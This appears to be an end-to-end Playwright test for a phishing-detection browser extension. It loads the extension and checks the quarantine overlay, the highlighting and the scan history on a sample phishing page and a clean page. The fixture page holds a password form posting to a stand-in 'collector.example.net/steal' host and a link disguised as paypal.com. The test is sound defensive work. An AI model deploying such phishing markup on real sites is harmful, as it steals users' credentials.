// End-to-end: load the unpacked extension into Chromium, serve test pages,
// trigger a scan the way the popup does (RUN_SCAN to the tab), and check the
// page reaction and the stored scan history.
const { chromium } = require('playwright');
const http = require('node:http');
const path = require('node:path');
const os = require('node:os');
const fs = require('node:fs');
const assert = require('node:assert/strict');

const PAGES = {
  '/phish': `<!doctype html><html><body>
    <h1>Your account is suspended</h1>
    <p>Urgent: verify your account immediately or it will be locked. Confirm your password now.</p>
    <form action="https://collector.example.net/steal" method="post">
      <input name="user"><input type="password" name="pw"><button>Login</button>
    </form>
    <a href="https://evil.example.net/login">https://www.paypal.com</a>
  </body></html>`,
  '/clean': `<!doctype html><html><body><h1>Recipes</h1><p>Mix flour and water.</p><a href="/clean">Home</a></body></html>`,
};

async function main() {
  const server = http.createServer((req, res) => {
    const body = PAGES[req.url];
    res.writeHead(body ? 200 : 404, { 'content-type': 'text/html' });
    res.end(body || 'not found');
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const base = `http://127.0.0.1:${server.address().port}`;

  const ext = path.resolve(__dirname, '..');
  const profile = fs.mkdtempSync(path.join(os.tmpdir(), 'cyberops-e2e-'));
  const ctx = await chromium.launchPersistentContext(profile, {
    channel: 'chromium',
    headless: true,
    args: [`--disable-extensions-except=${ext}`, `--load-extension=${ext}`],
  });

  try {
    let [sw] = ctx.serviceWorkers();
    if (!sw) sw = await ctx.waitForEvent('serviceworker');

    async function scan(url) {
      const page = await ctx.newPage();
      await page.goto(url);
      await page.waitForFunction(() => document.getElementById('cyberops-styles'));
      await sw.evaluate(async (u) => {
        const [tab] = await chrome.tabs.query({ url: u });
        await chrome.tabs.sendMessage(tab.id, { type: 'RUN_SCAN' });
      }, url);
      return page;
    }

    // High-risk page: quarantine overlay, flagged form and link.
    const phish = await scan(`${base}/phish`);
    await phish.waitForSelector('.cyberops-overlay', { timeout: 5000 });
    assert.equal(await phish.locator('form.highlight-danger').count(), 1, 'cross-origin password form is highlighted');
    assert.equal(await phish.locator('a.highlight-danger').count(), 1, 'mismatched link is highlighted');
    await phish.click('.cyber-btn');
    assert.equal(await phish.locator('.cyberops-overlay').count(), 0, 'dismiss removes the overlay');

    // Clean page: no overlay, no banner.
    const clean = await scan(`${base}/clean`);
    await clean.waitForTimeout(500);
    assert.equal(await clean.locator('.cyberops-overlay, #cyberops-banner').count(), 0, 'clean page is left alone');

    // Background worker stored both scans, newest first.
    let history = [];
    for (let i = 0; i < 20 && history.length < 2; i++) {
      history = await sw.evaluate(() => chrome.storage.local.get({ scanHistory: [] }).then((d) => d.scanHistory));
      if (history.length < 2) await new Promise((r) => setTimeout(r, 100));
    }
    assert.equal(history.length, 2, 'two scans recorded');
    assert.equal(history[0].url, `${base}/clean`);
    assert.equal(history[0].score, 0);
    assert.equal(history[1].url, `${base}/phish`);
    assert.ok(history[1].score >= 70, `phishing page scored ${history[1].score}`);

    console.log(`e2e ok: phishing page scored ${history[1].score}, clean page 0, history recorded`);
  } finally {
    await ctx.close();
    server.close();
    fs.rmSync(profile, { recursive: true, force: true });
  }
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
